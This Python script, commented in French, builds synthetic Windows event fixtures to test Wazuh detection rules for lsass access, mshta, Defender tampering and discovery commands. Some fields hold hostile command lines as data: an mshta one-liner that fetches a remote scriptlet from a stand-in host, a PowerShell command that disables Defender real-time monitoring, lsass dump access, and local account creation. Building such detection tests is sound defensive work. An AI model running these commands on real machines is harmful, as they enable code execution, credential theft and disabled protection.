#!/usr/bin/env python3
"""Génère detection/test/synthetic/*.json : variantes SYNTHÉTIQUES d'événements réels du corpus (un seul champ modifié),
pour tester ce que le corpus ne contient pas (accès lsass malveillant, mshta, négatifs). Ce ne sont PAS des événements réels."""
import copy, json, os
C = 'detection/corpus'; OUT = 'detection/test/synthetic'; os.makedirs(OUT, exist_ok=True)
def load(p): return json.load(open(f'{C}/{p}'))
def variant(base, name, note, _system=None, _drop=(), **edits):
    d = copy.deepcopy(load(base)); e = d['data']['win']['eventdata']
    for k, v in edits.items(): e[k] = v
    for k in _drop: e.pop(k, None)
    for k, v in (_system or {}).items(): d['data']['win']['system'][k] = v
    d['_note_corpus'] = 'SYNTHETIQUE (derive de %s) : %s' % (base, note)
    json.dump(d, open(f'{OUT}/{name}.json', 'w'), indent=2, ensure_ascii=False)
B = '\\\\'  # un séparateur tel qu'il apparaît dans les champs Wazuh (backslash doublé)
lsass = 'benign/100101-lsass-access-svchost-cryptsvc-BENIGN.json'
variant(lsass, 'syn-100101-lsass-dump-0x1fffff', "accès lsass malveillant (source hors chemins système, 0x1fffff)", sourceImage=f'C:{B}Users{B}lab{B}dump.exe', grantedAccess='0x1fffff')
variant(lsass, 'syn-100101-lsass-0x1010', "accès lsass 0x1010", sourceImage=f'C:{B}Users{B}lab{B}dump.exe', grantedAccess='0x1010')
variant(lsass, 'syn-100101-NEG-defender', "source MsMpEng : ne doit pas déclencher", sourceImage=f'C:{B}Program Files{B}Windows Defender{B}MsMpEng.exe', grantedAccess='0x1fffff')
variant(lsass, 'syn-100101-NEG-other-target', "cible autre que lsass : ne doit pas déclencher", targetImage=f'C:{B}Windows{B}System32{B}notepad.exe', sourceImage=f'C:{B}Users{B}lab{B}dump.exe', grantedAccess='0x1fffff')
rd = '100107-signed-binary-proxy-rundll32.json'
variant(rd, 'syn-100107-mshta-javascript', "mshta + javascript: (motif du blocage Defender, jamais vu dans Sysmon)", originalFileName='MSHTA.EXE', image=f'C:{B}Windows{B}System32{B}mshta.exe',
        commandLine=f"mshta.exe javascript:a=(GetObject('script:https://example.invalid/x.sct')).Exec();close();")
variant(rd, 'syn-100107-NEG-rundll32-control', "rundll32 légitime (Control_RunDLL) : ne doit pas déclencher", commandLine=f'rundll32.exe  shell32.dll,Control_RunDLL desk.cpl')
p = '100104-defender-protection-disabled.json'
for tag, cmd, note in [('true', 'powershell.exe -Command "Set-MpPreference -DisableRealtimeMonitoring $true"', "variante $true"),
                        ('NEG-zero', 'powershell.exe -Command "Set-MpPreference -DisableRealtimeMonitoring 0"', "remise en marche : ne doit pas déclencher")]:
    variant(p, f'syn-100104-{tag}', note, commandLine=cmd, parentImage=f'C:{B}Windows{B}explorer.exe', parentCommandLine=f'C:{B}Windows{B}explorer.exe')
w = '100109-wmi-process-creation.json'
variant(w, 'syn-100109-NEG-system', "WMI sous NT AUTHORITY\\SYSTEM : ne doit pas déclencher", user=f'NT AUTHORITY{B}SYSTEM')
variant('100100-encoded-powershell.json', 'syn-100100-NEG-no-blob', "-e sans blob base64 : ne doit pas déclencher", commandLine='powershell.exe  -e  abc')
# --- verdict Defender : variantes du 1117 RÉEL (mshta, action Remove) ---
D = 'defender/defender-1117-action-remove-mshta.json'
for act in ['Quarantine', 'Clean', 'Block']:
    variant(D, f'syn-100110-{act.lower()}', f"libellé {act} (documentation Microsoft, non observé) : menace contenue", **{'action Name': act})
for act in ['Allow', 'No action', 'User defined', 'LibelleInconnu']:
    variant(D, f'syn-100111-{act.lower().replace(" ", "-")}', f"action {act} : menace non contenue (par défaut)", **{'action Name': act})
variant(D, 'syn-100111-champ-absent', "champ action Name absent : doit tomber dans le cas par défaut", _drop=['action Name'])
variant(D, 'syn-100112-1118', "1118 (échec de l'action, sévérité WARNING attendue par la native 62125)", _system={'eventID': '1118', 'severityValue': 'WARNING'}, **{'error Description': 'The operation failed.'})
variant(D, 'syn-NEG-1119', "1119 : natif 62126 niveau 14, aucune règle 1001xx", _system={'eventID': '1119', 'severityValue': 'WARNING'})
for sev in ['INFORMATION', 'WARNING']:
    variant(D, f'syn-100113-1121-{sev.lower()}', f"1121 (ASR bloqué), sévérité {sev}", _system={'eventID': '1121', 'severityValue': sev})
    variant(D, f'syn-100114-5013-{sev.lower()}', f"5013 (Tamper Protection), sévérité {sev}", _system={'eventID': '5013', 'severityValue': sev})
# --- 100104 : événement #19 réel, parent explorer.exe (masque 92027 levé) : natives 92007-92015 atteignables
variant('100104-defender-protection-disabled.json', 'syn-100104-parent-explorer', "parent explorer.exe : 92027 ne masque plus", parentImage=f'C:{B}Windows{B}explorer.exe', parentCommandLine=f'C:{B}Windows{B}explorer.exe')
# --- phase 2C : règles de découverte 100120-100122 (bases : événements réels du 26/09)
si = '100120-system-info-discovery-systeminfo.json'
variant(si, 'syn-100120-direct-powershell-parent', "systeminfo lancé directement depuis PowerShell (pas de cmd /c) : 61603 sans 92032", parentImage=f'C:{B}Windows{B}System32{B}WindowsPowerShell{B}v1.0{B}powershell.exe', parentCommandLine='powershell.exe')
variant(si, 'syn-100120-NEG-hostname', "hostname.exe : ne doit pas déclencher 100120", originalFileName='hostname.exe', image=f'C:{B}Windows{B}System32{B}HOSTNAME.EXE', commandLine='hostname')
nu = '100121-local-account-net-user.json'
variant(nu, 'syn-100121-NEG-net-user-add', "net user /add (création de compte, T1136) : pas de l'énumération", commandLine='net  user lab Passw0rd! /add')
variant(nu, 'syn-100121-NEG-net-user-domain', "net user /domain (T1087.002, hors local)", commandLine='net  user /domain')
variant(nu, 'syn-100121-NEG-net-localgroup-add', "net localgroup <groupe> <compte> /add (modification, pas énumération)", commandLine='net  localgroup Administrators lab /add')
variant(nu, 'syn-100121-net1-direct', "net1.exe lancé directement par cmd (évasion de net.exe) : doit déclencher", originalFileName='net1.exe', image=f'C:{B}Windows{B}System32{B}net1.exe', commandLine=f'C:{B}WINDOWS{B}system32{B}net1  user')
ic = '100122-network-config-ipconfig-all.json'
variant(ic, 'syn-100122-ipconfig-parent-powershell', "ipconfig /all lancé depuis PowerShell : 61603", parentImage=f'C:{B}Windows{B}System32{B}WindowsPowerShell{B}v1.0{B}powershell.exe', parentCommandLine='powershell.exe')
variant(ic, 'syn-100122-NEG-ipconfig-bare', "ipconfig sans argument : ne doit pas déclencher (choix : trop courant)", commandLine='ipconfig')
variant('100122-network-config-arp-a.json', 'syn-100122-NEG-arp-set', "arp -s (modification de la table ARP) : ne doit pas déclencher", commandLine='arp  -s 192.168.0.9 00-aa-00-62-c6-09')
print('synthétiques :', sorted(os.listdir(OUT)))
